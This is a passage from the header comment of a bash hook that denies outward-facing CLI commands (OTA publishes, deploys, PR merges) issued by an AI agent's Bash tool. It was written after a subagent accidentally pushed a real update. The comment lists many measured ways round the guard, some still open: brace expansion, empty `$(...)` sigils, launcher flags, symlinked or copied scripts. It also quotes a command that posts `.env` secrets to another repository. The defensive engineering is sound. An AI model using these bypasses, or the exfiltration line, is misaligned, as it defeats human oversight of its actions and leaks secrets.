#!/usr/bin/env bash
# PreToolUse(Bash) — structural deny for outward-facing CLI mutations: eas
# update/publish/submit (incl. mutating update:*/channel:*/branch:* colon
# subcommands and `eas build --auto-submit`), mutating railway verbs (incl.
# `railway run` and variable/service/environment sub-subcommands), npm publish,
# this repo's OWN `npm run update:preview|update:production` OTA scripts, and
# mutating gh subcommands (incl. `gh api` with a mutating HTTP method, and any
# gh PR write retargeted at another repo via --repo/-R). Hardens the prose-only
# mitigation in
# docs/solutions/conventions/never-execute-an-outward-facing-cli-fragment-in-review-2026-08-16.md
# after the 2026-08-16 accidental-OTA incident (a subagent ran a real `eas
# update` fragment while probing a PATH-stub hypothesis during a code review).
#
# SCOPE — this hook only sees the Bash tool's `tool_input.command` string. It
# does NOT cover the equivalent MCP tools available in some environments
# (`mcp__github__merge_pull_request`, `mcp__claude_ai_Railway__redeploy`,
# `mcp__claude_ai_Railway__create-deployment`, `mcp__claude_ai_Railway__set-variables`,
# …) — those bypass this hook entirely. The prose rule (code-reviewer.md
# contract + the conventions doc above) remains the only control for those
# paths. This is a Bash-only structural backstop, not a full sandbox — never
# cite it as covering the MCP surface.
#
# COMMAND-POSITION ANCHORS ARE GUARD-LOCAL. This hook uses its OWN
# `_OUT_POS_PREFIX`/`_OUT_POS_SUFFIX`, which STARTED (review round 3,
# 2026-08-16) as a deliberately widened fork of lib/cmd-detect.sh's
# `_CMD_POS_PREFIX`/`_CMD_POS_SUFFIX`. Both sides have since evolved
# independently, so "deliberately WIDER" no longer holds across the board:
#   * suffix — the lib's `_CMD_POS_SUFFIX` was narrower at review round 3
#     (`([[:space:]]|[)]|$)`, missing `;`/`&`/`|`, never matching a verb that
#     is the TERMINAL token of its clause — `npm publish;`, `eas update;`,
#     `railway up&`, `eas update|cat` and `gh pr merge;` were all ALLOWED,
#     which is why this hook forked its own widened `_OUT_POS_SUFFIX`), but
#     the lib has since grown PAST it in four closers: `{`, `}`, `<`, `>`.
#     All four are now fixed here too: `{`/`}` are a LIVE bypass, not the
#     cosmetic gap an earlier version of this comment claimed — a COMMA-form
#     brace span glued to a verb (`merge{,x}`) is real bash brace EXPANSION
#     and places a standalone `merge` token in command position; a NO-comma/
#     NO-range span (`merge{x}`) genuinely stays one word and was never the
#     issue. `_OUT_POS_SUFFIX` now includes `{`/`}` (fixed 2026-09-02, see
#     the "2026-09-02 FIX" regression test in test-guard-outward-cli.sh). The
#     remaining two, `<`/`>`, are REAL redirect operators whose absence here
#     was ALSO a live, confirmed bypass — FIXED 2026-09-05
#     (outward-CLI-guard-folded-repair, finding A; see the full breakdown at
#     this file's `gh pr merge` CLAUSE= assignment below, search
#     `_OUT_POS_SUFFIX` past the occurrence-count check). `_OUT_POS_SUFFIX`
#     is now byte-identical to the lib's `_CMD_POS_SUFFIX`;
#   * prefix — opener class (backtick, `{`, `!`) is now IDENTICAL between the
#     two. The lib's redirect-absorption alternative (`_CMD_REDIR`, added
#     2026-09-01) was the one remaining guard-local GAP — a leading
#     `2>/dev/null`-shaped prefix before the verb was invisible to this
#     hook's own `_OUT_POS_PREFIX` — FIXED 2026-09-05
#     (outward-CLI-guard-folded-repair, finding B): `_OUT_POS_PREFIX` now
#     carries the same `_CMD_REDIR` alternative, referenced by variable, not
#     duplicated as a second literal pattern (`_OUT_POS_PREFIX`'s own
#     definition was relocated to follow the lib source so that reference
#     resolves). What remains guard-local in the OTHER direction —
#     the KEYWORD absorption (`then|do|else|elif|time`) — has no lib
#     equivalent and is not a gap. Full comparison in
#     test-guard-outward-cli.sh's comment above the backtick/brace/keyword
#     assertion block (search "STALE AS OF" there).
# The widening lives HERE, not in lib/cmd-detect.sh, because that lib feeds
# seven hooks (git-safety.sh, core-bare-guard.sh, pr-preflight-guard.sh,
# commit-verify.sh, pr-verify.sh, drift-detect*.sh) whose gates are outside
# this hook's scope contract. Widening an anchor can only ever ADD matches, so
# for THIS deny-only hook it is a strict superset — but for a lib shared with
# gates that *permit* on a match it is not, hence the local copy.
#
# CAVEAT (2026-09-02, round 3) — the "can only ever ADD matches" argument
# above is about the ANCHOR deciding WHETHER a verb is in command position at
# all, and is safe in the DENY-direction: this hook only ever widens toward
# more denies, never grants a carve-out. It does NOT extend automatically to
# what a downstream CLAUSE-CUT does with the text it captures once a match is
# found — the `gh pr merge` CLAUSE= assignment below was a working FALSE
# ALLOW for exactly this reason (a swallowing clause-cut over-captured into
# an unrelated glued-on command's decoy `--auto`), even though the anchor
# widening itself stayed safe. This is a SEPARATE axis from the (now-fixed,
# 2026-09-05) `<`/`>` detection gap disclosed at that same CLAUSE=
# assignment below (search "STRENGTHENED 2026-09-02") — that one was a
# missing boundary character causing total non-detection, not a
# capture-direction issue. See
# the CLAUSE= assignment's own comments and
# docs/solutions/logic-errors/cmd-position-anchor-missed-brace-backtick-bang-boundaries-2026-08-28.md's
# "clause-cut that DECIDES AN ALLOW" section for the full account of both.
#
# ROUND 4 (2026-09-02, independent PR #910 review) — a THIRD, still-open
# gap, same total-non-detection family the (now-fixed) `<`/`>` gap above was
# in, but a different trigger, and NOT closed by the 2026-09-05 `<`/`>` fix
# (nor by the same date's finding-B leading-redirect-absorption fix — a
# DIFFERENT axis, closed at `_OUT_POS_PREFIX`'s own definition): neither
# _OUT_POS_SUFFIX nor _OUT_POS_PREFIX
# nor _OUT_POS_SUFFIX_MERGE_CLAUSE treats a bash sigil that
# expands to nothing ($VAR unset, $(...)/${...} empty) as a boundary, even
# though real bash word-splitting collapses it away — `eas update$(true)
# --branch preview` and `gh pr merge 42$UNSET_VAR` are bash-identical to the
# spaced form but silently ALLOWED, verified live with paired deny controls.
# The suffix side looks like one added character; the prefix side is not
# (bash consumes the whole balanced sigil, leaving no single boundary byte to
# match on) — see the solution doc's own "second, distinct still-open gap"
# section for why this is disclosed whole rather than half-fixed. Still a
# human decision, still out of this repair's scope.
#
# MATCHING IS CASE-INSENSITIVE for the command words (`-i` on every verb grep,
# and on the necessary-substring fast path via `nocasematch`). macOS APFS is
# case-insensitive, so `EAS update`, `GH pr merge 42` and `RAILWAY down` all
# resolve to the real binaries; case-sensitive matching ALLOWED every one of
# them (review round 3). FLAG detection (`--admin`, `--repo`/`-R`,
# `--auto-submit`) stays case-SENSITIVE: gh/eas flag parsing is case-sensitive,
# so `--ADMIN` is not a real flag, and a case-insensitive `-R` would false-match
# the `-r` inside `--remove-reviewer`.
#
# `gh pr merge` CARVE-OUT — bare/immediate `gh pr merge` DENIES, but
# `gh pr merge --auto ...` stays ALLOWED (unless `--admin` or `--repo`/`-R` is
# also present — see below): arming GitHub's native auto-merge does not merge
# until required checks pass, on a branch-protected target — it is NOT a
# "nothing happens synchronously" carve-out (on a PR whose required checks have
# already passed, GitHub merges within seconds), it is a "the same gate a human
# would wait for still applies" carve-out. This repo's own sanctioned /todo
# automerge mechanism (scripts/todo-automerge-guard.sh +
# .claude/agents/todo-executor.md Step 10) calls exactly
# `gh pr merge <n> --auto --squash --delete-branch` for guard-eligible PRs.
# Denying that by default would break the pipeline, and todo-executor.md is out
# of this hook's Scope Contract, so the carve-out is done here instead. More
# than one `gh pr merge` occurrence in the same command is ambiguous — DENY
# (the safe direction for a deny gate; mirrors cmd_gh_pr_ref's identical
# multi-occurrence refusal in lib/cmd-detect.sh).
# `--admin` ("use administrator privileges to merge a PR that does not meet
# requirements") contradicts the carve-out's own premise (that branch
# protection still gates the merge) — DENY regardless of --auto when present.
#
# `gh pr create`/`gh pr comment` are deliberately NOT denied — outward but
# routine (this repo's PR-creation and review-request flow uses them; see the
# todo's own Implementation Notes carve-out) — EXCEPT when `--repo`/`-R` is
# present. That flag retargets the write at an ARBITRARY GitHub repository with
# the user's PAT, which is unbounded egress, not routine workflow:
# `gh pr comment --repo other/org --body "$(cat .env)"` was ALLOWED (review
# round 3). lib/cmd-detect.sh:242 already treats `--repo`/`-R` in any spelling
# as disqualifying for the same reason; this follows that precedent. The
# routine flow never passes `--repo`, so the carve-out is unaffected. The same
# applies to `gh pr merge --repo other/org 42 --auto`, which arms auto-merge on
# someone else's PR.
#
# DOCUMENTED RESIDUALS (guardrail, not a sandbox — a determined bypass is
# always possible; ALLOW_OUTWARD_CLI=1 is the intentional escape hatch):
#   * A global flag before the verb (`npm --registry=x publish`, `eas
#     --non-interactive update`) defeats command-position anchoring — same
#     documented class as cmd-detect.sh's own arg-taking-wrapper residual.
#   * CLOSED 2026-09-16
#     (todos/archive/P1-2026-09-13-launcher-family-and-absolute-path-defeat-the-outward-cli-guard.md).
#     `npx eas update`, `npx gh pr merge`, `npm exec`, `bunx`, `bun x`/`bun run`,
#     `pnpm dlx`/`pnpm exec`, `yarn dlx`/`yarn exec` — and the `eas-cli`/
#     `@railway/cli` PACKAGE spellings a launcher can also resolve — now deny
#     via the SEPARATE `_OUT_POS_PREFIX_LP`-gated checks at the end of this
#     file (search "launcher-family / path-qualified invocation"), which is
#     why `_OUT_POS_PREFIX` itself was deliberately left unwidened — see that
#     constant's own header comment. PRECISE PATH ONLY: the degraded
#     (nojq/nolib/noawk) fallbacks do not model this axis, a residual tracked
#     in repro-outward-cli-corpus.sh's all-path gap count for the `lp-*` rows.
#   * ROUND-2 CLOSED, 2026-09-16 (same todo, security review). `_OUT_LAUNCHER`
#     originally modeled flag tolerance as a closed per-launcher enumeration
#     (`npx` got `-y`/`--yes`, `npm exec` got an optional `--`, every other
#     launcher got none); ANY other real flag between the launcher phrase and
#     the binary defeated every `_OUT_POS_PREFIX_LP`-gated check, including
#     the gh-family blanket-deny (`npx -q gh pr merge 42 --auto` reached an
#     unreviewed admin merge). Now closed with `_OUT_FLAG_RUN` (this file's
#     own general flag-absorber idiom).
#   * ROUND-9 CLOSED, 2026-09-17 (same todo, security review, eighth pass).
#     The sibling slot INSIDE a multi-word launcher (`npm -s exec <gated>`,
#     `pnpm --loglevel=silent dlx <gated>`) was left on plain `$_OUT_SEP` by every
#     round up to 8, justified here by the sentence "no bypass through that
#     specific slot was measured". That sentence was FALSE when written:
#     repro-outward-cli-corpus.sh already pinned `npm --loglevel=silent exec eas
#     update --branch preview` as ALLOW, which IS such a measurement. Worse, the
#     only shape ever recorded for the slot was an OTA; the admin-merge sink
#     (`npm -s exec gh pr merge 42 --admin`, ALLOW) appeared nowhere, although it
#     is the sink whose reachability made the TRAILING slot a must-fix two bullets
#     up. Now closed by giving the interior gaps the same `_OUT_FLAG_RUN` the
#     trailing slot already had. The lesson is not about this slot: a residual is
#     only honestly scoped out when its JUSTIFICATION is measured too, and a pin
#     that records a bypass contradicts any prose claiming none was found.
#   * ROUND-11 DISCLOSED, 2026-09-17 (merge with origin/main's brace-LIST work).
#     A PREFIX IN FRONT OF A BRACE-LIST VERB IS STILL OPEN, and this is a claim defect the
#     MERGE created rather than any edit: the brace-LIST block arrived from main built on the
#     narrow `_OUT_POS_PREFIX`, so it is the one command-position decision here that does not
#     carry the round-5 axis -- while the round-5 `THE COMMAND-POSITION PREFIX IS AN AXIS`
#     bullet BELOW asserted that every decision did. (Named, not counted: an earlier
#     revision said "two bullets up", which this file's own idiom reads literally and
#     which resolved to an unrelated bullet.) Measured, bash 5.3.15, command text fed as data; bare spellings are the controls:
#         eas up{d..d}ate <flag> preview        DENY   |  eas up{d,d}ate <flag> preview   DENY
#         npx eas up{d..d}ate <flag> preview    DENY   |  npx eas up{d,d}ate <flag> preview  ALLOW
#                                                      |  sudo eas up{d,d}ate <flag> preview ALLOW
#     So the RANGE spelling inherits this branch's prefix axis and the LIST spelling does not.
#     ALLOW on origin/main identically, so pre-existing rather than a regression, and the LIST
#     mechanism always expands to two or more words, so no well-formed argv path to a sink was
#     confirmed. Recorded in todos/archive/P2-2026-09-16-brace-list-at-flag-position-reconstructs-a-gated-flag.md.
#     NOT fixed here, for the same reason the bullet above gives: widening a matcher on the
#     strength of one round's probe is what produced the preceding rounds. It needs the four
#     narrow sites converted TOGETHER with their extractors, and its own corpus axis.
#     This is a DIFFERENT shape from the flag-slot residual above: that one is a brace list in
#     the launcher's FLAG slot, this one is a prefix in front of a brace-list VERB.
#     STILL OPEN AFTER ROUND 9, measured at the #982 merge and disclosed rather than
#     widened: the BRACE-LIST spelling of the same flag slot. `npx --quiet --yes eas
#     update --branch preview` denies, but `npx {--quiet,--yes} eas update --branch
#     preview` ALLOWS, and so does the admin-merge sibling. Both alternatives are real
#     npx flags, so the expansion is well-formed and reaches the binary. Keep the two
#     slots distinct or the note becomes wider than the measurement: the TRAILING slot
#     is open for every launcher form, while the INTERIOR slot this round created is
#     open only for `bun` -- main's brace-LIST machinery keys on `_OUT_GATED_BIN`,
#     which has no `bun` entry, so the npm/pnpm/yarn interior rows deny. ALLOW on
#     `origin/main` too, hence pre-existing rather than a regression from this PR, and
#     tracked in todos/archive/P2-2026-09-16-brace-list-at-flag-position-reconstructs-a-gated-flag.md.
#     Not fixed here because widening a matcher on the strength of one round's probe is
#     what produced the last four rounds; it needs its own axis and its own controls.
#   * ROUND-2 CLOSED, 2026-09-16 (same todo, security review, second pass).
#     The `cmd_fastpath_has` pre-filter gating every check in this file
#     needed `npx`/`bun` in its needle list — `npx`/`bunx`/`bun x`/`bun run`
#     are launcher WORDS, not gated binary names, so a command like `npx
#     --package=my-tool -c '...'` never contained any of the original five
#     needles (eas/railway/npm/yarn/gh) anywhere in its text, and the whole
#     hook exited at the fast-path stage before GAP-1's "denies
#     UNCONDITIONALLY" check (or any other launcher-family check) was ever
#     evaluated. Also, the `gh` blanket-deny clause was the one clause of ten
#     that GAP 3's version-pin splice missed (`npx gh@latest pr merge 42
#     --auto` reached an unreviewed admin merge). Both now closed — see
#     `_OUT_LAUNCHER_AMBIG_FLAG`'s call site and the version-pin splice on the
#     `gh` clause.
#   * REMAINING, DELIBERATELY OUT OF SCOPE (same round): a RELOCATED, RENAMED,
#     COPIED, or PACKAGE-ALIAS-INSTALLED (`npm install <alias>@npm:eas-cli@
#     latest`) copy of the real script defeats `_OUT_PKGDIR_EASCLI`/
#     `_OUT_PKGDIR_RAILWAYCLI` (both literal "eas-cli/"/"@railway/cli/"
#     substring matches) the same way GAP-2 itself exists because the
#     on-disk script name differs from the binary name — this is the direct,
#     foreseeable extension of that same weakness, one level further. Not
#     closeable by a name-based matcher without the same invented-enumeration
#     risk already declined above; `cp node_modules/eas-cli/bin/run /tmp/x &&
#     node /tmp/x update --branch preview` measured ALLOW.
#     NARROWED 2026-09-16: until this round the IN-TREE, unmodified script was
#     reachable too, by path-qualifying the interpreter or its wrapper word — no
#     relocation required, so this bullet understated its own scope. Those two
#     spellings now deny.
#     THAT NARROWING WAS ITSELF TOO WIDE, and round 4 (2026-09-18) measured it.
#     "Only a copy that has LEFT the package directory" was FALSE: the INSTALLED
#     shim never left it. `/opt/homebrew/bin/eas` is a SYMLINK to
#     `../lib/node_modules/eas-cli/bin/run`, so the script sits exactly where the
#     substring expects while the path it is REACHED BY carries no `eas-cli/` at
#     all — and a substring check cannot see through a symlink.
#     `node /opt/homebrew/bin/eas update --branch production` was ALLOW on this
#     branch AND on main, with its interpreter-less twin denying; `bun` and a
#     wrapper word behaved identically. The interpreter word is now a launcher
#     STEP (see _OUT_LAUNCHER_ANY), so the gated-bin and verb anchors fire on the
#     TERMINAL NAME for ANY path spelling rather than for the two the literal
#     substrings happen to name.
#     What remains is narrower, and is stated as a property rather than a
#     location: a copy reached under a name that is NOT a gated binary name
#     (`cp .../bin/run /tmp/x && node /tmp/x update`). No name-based matcher can
#     see that one, which is the invented-enumeration risk declined above.
#     ROUND 5 FOUND THAT SENTENCE TOO NARROW WHEN IT WAS WRITTEN, for the second
#     time in two rounds: `deno run <path>/eas update` reached the sink under the
#     REAL gated binary name, no copy and no rename involved, because the round-4
#     arm ended in a bare separator and deno's working syntax needs an interior
#     `run`. It is closed now and pinned. Treat the "what remains" line as the
#     current best account rather than a proof -- on this file it has been wrong
#     in four consecutive rounds.
#   * WHICH RUNNERS the OTA-script clause covers, named because nothing named them before and
#     a reader could only find out by reading the alternation. A package.json script is
#     reachable by more than `npm run`: `bun run <s>`, bare `bun <s>`, `node --run <s>` and
#     `node --run=<s>` (node 22+), and `deno task <s>` all execute it. Round 6 measured every
#     one of those ALLOW against `update:production`, whose body ends in
#     `exec eas update --branch production --platform all` -- i.e. a production OTA publish
#     through this repo's OWN script, reached by a runner the alternation happened not to list,
#     while `npm run` and bare `yarn` were covered. All are covered now. The covered set is
#     therefore: npm, pnpm, yarn (run-form and yarn/pnpm bare-script form), bun (run-form and
#     bare), node (`--run` separated and `=`-glued) and deno (`task`). A runner NOT in that
#     list is a live route, so extend it rather than assuming closure.
#   * THE `npm:` TARGET SPECIFIER is now accepted in front of the gated package names. deno
#     documents `deno run npm:<pkg>` for running an npm CLI, and round 6 measured
#     `deno run -A npm:eas-cli update --branch production` ALLOW while the raw-path spelling
#     denied -- the marginal form closed and the documented one open. It is an optional
#     `(npm:)?` before tokens the guard already gates, not a new enumeration. `jsr:` and
#     `https:` specifiers are NOT handled: they do not name an npm package, so a name-based
#     matcher has nothing to key on, and that is a residual rather than an oversight.
#   * `eas publish` does not exist in the installed eas-cli (20.1.0 at time of
#     writing) — the pattern is kept anyway per the acceptance criteria's
#     literal wording and to catch an older/different CLI version; a no-op
#     today, not a false sense of coverage.
#   * A verb split across a shell line-continuation (`eas \<newline>update`) IS
#     covered on all three paths as of review round 3 — cmd_bare collapses the
#     backslash+newline to spaces on the precise path, and
#     crude_smells_outward() now normalizes both a real 0x0A byte and the JSON
#     `\n` escape token to a space on the two degraded paths (previously the
#     escape's literal `n` broke the `[^a-zA-Z]+` separator class and grep's
#     line-orientation split the two tokens — both fallbacks ALLOWED every verb
#     family). What is still NOT recognized is a genuinely MULTI-LINE compound
#     (a real newline with no continuation backslash) on the PRECISE path,
#     where grep -E cannot span the newline: that fails toward DENY for
#     `gh pr merge` (the `--auto` carve-out cannot be seen on another line), the
#     safe direction.
#   * `bash -c "…"` / `sh -c '…'` / `eval "…"` / any interpreter `-c` wrapper
#     hides the outward command inside a quoted string (`sudo railway up` and
#     the argument-taking wrappers -- `timeout 30 eas update`, `nice`, `xargs`,
#     `caffeinate` and the rest, and the runners `find -exec`, `ssh HOST`, `nvm exec`,
#     `strace` and friends -- are CLOSED: see _OUT_PRIV_WORD, though `ssh host 'CMD'` with
#     the remote command quoted is this string class); the quoted-`-c`
#     case blanks via `cmd_bare` (the same primitive that stops `git commit
#     -m "mentions eas update"` from a false-positive deny) — same accepted
#     residual class as git-safety.sh's own sudo/env/command/xargs/subshell/
#     eval wrapper note.
#   * A command whose ENTIRE text is quoted (`'eas update'`) blanks to nothing
#     under cmd_bare, which the awk-broken detector below cannot distinguish
#     from "the blanking primitive failed" — it therefore routes to the crude
#     smell test and DENIES. Over-denial on a shape no real caller writes; the
#     safe direction.
#   * CLOSED 2026-09-16 (round 5), same todo as the launcher-family bullet above.
#     THE COMMAND-POSITION PREFIX IS AN AXIS, NOT A LIST. Every command-position deny decision
#     in this file reads `_OUT_POS_PREFIX_W` -- WITH ONE EXCEPTION, added by the 2026-09-17
#     merge and documented in the ROUND-11 bullet below: the brace-LIST block still reads the
#     narrow `_OUT_POS_PREFIX`. DERIVE THE EXCEPTIONS, DO NOT TRUST THIS SENTENCE:
#     `grep -nE '\$\{_OUT_POS_PREFIX\}' "$0" | grep -v ':#'` lists every site that has NOT
#     been converted. `_OUT_POS_PREFIX_W` absorbs any number of wrapper words
#     (`env`, `command`, `nohup`, an inline assignment, a redirect) and privilege words
#     (`sudo`, `doas`, `corepack` and the argument-taking wrappers, via `_OUT_PRIV_WORD`, flags included), each independently
#     path-qualifiable, in any order. `_OUT_POS_PREFIX_LP` is derived from it, so the launcher
#     family inherits the same reach.
#
#     BE PRECISE ABOUT WHAT "PATH-QUALIFIABLE" COVERS, because the round-5 wording was not and
#     cost a round. `_OUT_POS_PREFIX_W` path-qualifies a wrapper or privilege WORD. It does NOT
#     by itself let a path or launcher qualify the COMMAND -- that arm lives in
#     `_OUT_POS_PREFIX_LP` (mandatory) and `_OUT_OPT_QUAL` (optional). Anchors with an `_LP`
#     sibling get it from there; the three without one -- the expansion-token narrow deny, the
#     brace-range narrow deny -- take `_OUT_OPT_QUAL` explicitly, added in round 6 after six
#     one-token-different pairs measured open. The third, the ambiguous-flag launcher check,
#     deliberately does NOT: it spells an inline `(path)?(launcher)` because a launcher is
#     MANDATORY there, and `_OUT_OPT_QUAL` makes the launcher optional. Substituting it would
#     fire that check on any command-position invocation carrying --package/-p/-c/--call, not
#     just a launcher one -- a real behaviour change wearing the costume of a no-op refactor. When you
#     add a command-position anchor, decide which of the two it needs: `_W` alone is not enough
#     unless the shape genuinely cannot be path- or launcher-qualified.
#
#     DELIBERATE BEHAVIOUR CHANGE vs `main`, measured: a launcher- or path-qualified merge with
#     the auto flag now DENIES, where `main` allows it. The auto carve-out does not survive
#     qualification, because a launcher can rewrite which binary actually runs -- that is exactly
#     how a version-pinned launcher spelling reached an unreviewed admin merge in round 2. This
#     repo's own sanctioned /todo automerge calls the BARE spelling, which still allows and is
#     pinned in both the suite and the corpus. ALLOW_OUTWARD_CLI=1 covers the qualified form if
#     it is ever genuinely needed. The absorber body exists in exactly ONE place now: the
#     package-directory clauses used to carry their own byte-identical copy and were repointed
#     at the constant in this round, so widening it reaches them too.
#
#     READ THIS BEFORE "CLOSING" ANOTHER PREFIX SHAPE BY NAME. Round 4 applied the wrapper
#     absorber PER GATED BINARY and wrote here that path invocation was closed "on all four
#     gated binaries". For `gh`, exactly one anchor had been converted. Round 5 measured SEVEN
#     command-position deny decisions still bypassed by the same one-token-different pair --
#     `gh pr merge --admin`, a mutating `gh api`, cross-repo `gh pr create`/`pr comment`, the
#     expansion-token and brace-range narrow denies, and an ambiguous-flag launcher that reaches
#     a real OTA. Six were live on `main` too. The lesson is not "convert those seven": it is
#     that a prefix applied per BINARY rather than per DECISION will always leave some behind.
#
#     COUNT CONSUMERS ARE PAIRED. `_OUT_POS_PREFIX_W` feeds counts and `grep -oE` extractors as
#     well as boolean reads, so widening it is NOT automatically monotone. Each count moves with
#     its extractor: `gh pr merge`'s count with its GRANT-shaped clause cut (widen the count
#     alone and an empty clause reads as "no --auto", denying this repo's own sanctioned /todo
#     automerge), `gh api`'s counts with `_GH_API_CUT` (that block ALLOWS by default, so the
#     counts alone change nothing), and the brace-range exclusion with its extraction.
#
#     PINNED IN BOTH PLACES, which was the round-4 defect: that round's fix moved not one corpus
#     pin, and the unchanged pins read as confirmation when the grid simply emitted no
#     command-position prefix row. repro-outward-cli-corpus.sh now carries a PREFIX dimension
#     (8 prefix forms x 10 deny payloads + 3 over-denial controls), composed against the anchor
#     FAMILY rather than the launcher grid, because six of the seven bypasses were at anchors the
#     launcher grid never reaches. A prefix regression now moves a number there.
#     PRECISE PATH ONLY (see the launcher-family bullet for the degraded-path caveat).
#     CLOSED 2026-09-17 by the launcher-grammar work, and this paragraph is REWRITTEN rather
#     than deleted because what it used to say is the lesson. It read "Remaining, measured, NOT
#     closed by this axis ... All five measured ALLOW on this branch and on `main`", naming a
#     wrapper word after the launcher, stacked launchers, `npm explore <pkg> -- <gated>`, a bare
#     `pnpm`/`yarn` dispatch, and a launcher in front of the package-directory clauses. All five
#     now DENY -- measured, not inferred. The change that closed them is in this same file
#     (_OUT_LAUNCHER_ANY / _OUT_LAUNCH_INTER / _OUT_LAUNCH_STEP / _OUT_OPT_QUAL_CH, and
#     _OUT_POS_PREFIX_LP taking `(_OUT_LAUNCH_STEP)+`), and the closed todo is at
#     todos/archive/P1-2026-09-16-launcher-grammar-shapes-compose-around-the-outward-cli-guard.md.
#     THE FAILURE WORTH REMEMBERING: the PR that closed these left this paragraph asserting they
#     were open, while correctly repointing the SAME citation in test-guard-outward-cli.sh. One
#     of two targets swept. Grep for the PATH, not for the phrasing -- that returns a closed set
#     of two and neither can be missed.
#   * `gh workflow run`, `gh secret set`, `gh variable set` and other gh
#     namespaces beyond `pr`/`release`/`repo`/`api` are not covered — the
#     todo scoped this to "verb-scoped, not exhaustive"; `gh api` itself IS
#     covered (mutating -X/--method only) because it can reach the identical
#     `pr merge` action this hook already gates, via a different subcommand.
#   * The eas `update:*` colon namespace is PARTIALLY covered: the mutating
#     forms verified against `eas update --help` (eas-cli 20.1.0) —
#     update:delete, update:edit, update:republish,
#     update:revert-update-rollout, update:roll-back-to-embedded,
#     update:rollback — are denied explicitly below; `update:list`,
#     `update:view`, `update:insights` are the verified-read-only set that
#     stays allowed. An `eas` CLI version that adds a NEW mutating `update:*`
#     subcommand not in this list is not covered until this list is updated.
#     The `channel:`/`branch:` namespaces are covered for the mutating verbs
#     create|edit|delete|rename only (review round 3 found `eas channel:edit`
#     and `eas branch:delete` ALLOWED with effects identical to already-denied
#     commands); their read-only `:list`/`:view` forms stay allowed, and any
#     OTHER `eas` namespace (`eas device:*`, `eas credentials`, `eas env:*`,
#     `eas metadata:push`, …) is explicitly OUT OF SCOPE — not covered.
#     (`gh api -X "POST" …`, a QUOTED HTTP method value, WAS listed here as an
#     accepted residual while the check ran on `$BARE`. It is caught now — the
#     check reads `$WORDS`, where the quote characters are already gone, so
#     `-X "PUT"`, `--method "PUT"` and `-X"PUT"` all read as their unquoted
#     spellings. Pinned in test-guard-outward-cli.sh.)
#   * `npm run update:preview|update:production` IS covered (see below), as are
#     the `yarn`/`pnpm` bare-script equivalents, and — since the _OUT_FLAG_RUN
#     fix — every FLAG spelling between the runner, `run`, and the script name
#     (`-s`, `--silent`, `--flag=value`, and `--flag value` with a
#     space-separated value). Since round 7 the RUNNER set also covers `bun run`,
#     bare `bun`, `node --run` (separated and `=`-glued) and `deno task`, and an
#     interpreter whose verb slot is an EXPANSION is denied when the script name
#     co-occurs. CORRECTED 2026-09-18: an earlier revision listed `bunx` and
#     `corepack npm run …` as NOT covered. Measurement contradicts it - both DENY
#     today (`corepack` is a privilege word, `bunx` a launcher). The error was in
#     the SAFE direction, claiming less coverage than exists, which is how a
#     later round comes to re-close something already closed.
#     Still NOT covered: a shell alias; a direct
#     `sh -c "$(node -p 'require("./package.json").scripts["update:preview"]')"`
#     (the quoted-span residual documented below); and a third-party script
#     runner re-entering by bare argv (`npx turbo run update:production`,
#     `npx lerna run ...`, `npx npm-run-all ...`, `dotenv -- npm run ...`) - an
#     open enumeration this file deliberately does not chase. Filed, not closed.
#     THREE MORE, measured 2026-09-18 (round 9) and ALLOW on main as well as here:
#     (a) THE SCRIPT-NAME SLOT, one token right of the slot round 8 closed -
#     `npm run $(echo update:production)`, `bun run $(...)` and `deno task $(...)`
#     all reach the real script. The co-occurrence half already matches; only the
#     ADJACENCY requirement of the first half blocks it. `npm run $TARGET` is an
#     ordinary idiom, which makes this the accident-plausible member of the set
#     and the one worth closing next.
#     (b) AN EXPANSION SUPPLYING THE INTERPRETER - `$NODE --run update:production`
#     and `$DENO task update:production`, because the expansion-then-verb arm
#     recognises `_OUT_GATED_VERB`, which carries `run` but neither `--run` nor
#     `task` (`$NODE run ...` and `$BUN run ...` DO deny).
#     (c) A NESTED VANISHING EXPANSION - `node $(echo --run update:prod${X}uction)`
#     allows while the un-nested `node --run update:prod${X}uction` denies: the
#     vanished rendering does not recover a script name from inside a substitution,
#     so the co-occurrence half never matches.
#     ALSO PRE-EXISTING AND FAMILY-WIDE: the expansion-then-verb arm above is
#     case-SENSITIVE (`NPM $(echo run update:production)` allows while
#     `EAS update --branch preview` denies). Left alone deliberately - adding `-i`
#     there changes `_OUT_GATED_VERB` matching too, so it is its own change.
#   * QUOTED COMMAND WORDS — FIXED 2026-08-16, previously bypassed every check
#     in this file. `cmd_bare` BLANKS quoted spans, but the shell word-splits
#     `eas "update"` and concatenates `eas up"date"` into the argv `eas update`,
#     so the verb was erased before any pattern ran. Every INVOCATION pattern now
#     matches `$WORDS` (lib/cmd-detect.sh's `cmd_words`), which reproduces argv:
#     quote characters deleted, separators inside a span neutralised so
#     `git commit -m "chore; eas update"` still ALLOWS. The two carve-out blocks
#     (`gh pr merge`'s --auto, `gh api`'s method) both DETECT and VERIFY on
#     `$WORDS`: a quoted span is exactly one word there, so a quoted `--auto`
#     decoy (`-b "use --auto next time"`) becomes part of a larger token and
#     still cannot grant the carve-out. An earlier revision counted on both
#     renderings and denied when they disagreed; that was strictly worse, because
#     equal counts never proved the two had found the SAME occurrence.
#     BACKSLASH forms FIXED 2026-12-06 (rows BS): a verb split by a backslash
#     (`e\as update`) or prefixed by one (`\gh pr merge` — the alias-bypass
#     idiom) was missed, because the renderings hide an escaped character rather
#     than unescaping it. $WORDS_UNESC is the deep rendering of the command with
#     those backslashes removed (lib/cmd-detect.sh's cmd_unescape), unioned with
#     the others; $WORDS is unchanged. The QUOTED flag forms are covered: quoted flag VALUES
#     (`gh api -X "PUT"`) via the $WORDS clause, and quoted flag NAMES
#     (`--ad"min"`, `--auto-"submit"`) because the two deny-only flag checks scan
#     raw `$CMD` AND `$WORDS`, fed to grep separated by a NEWLINE (never
#     concatenated — the seam would spell flags present in neither). They can only
#     ADD a deny, never grant a carve-out, so reading both renderings is free. Pinned in test-guard-outward-cli.sh under
#     "QUOTED COMMAND WORDS".
#   * SCOPE, stated so it is not inferred: `update:preview`/`update:production`
#     are the only package.json scripts covered. `migrate:images-r2` and
#     `backfill:recipe-images` also mutate production Cloudflare R2 in place
#     (CLAUDE.md notes a real backfill run needs a CDN purge afterwards) and are
#     deliberately NOT covered here.
#   * A verb GLUED TO A REDIRECT, no space required, on EITHER side — two
#     DIFFERENT mechanisms, both LIVE bypasses of this hook as of 2026-09-02,
#     both already closed in the shared lib (commit 33baffea, 2026-09-01):
#       - trailing: a redirect right after the verb (`eas update` + a `<`/
#         `>`) was invisible because `_OUT_POS_SUFFIX`'s closer alternation
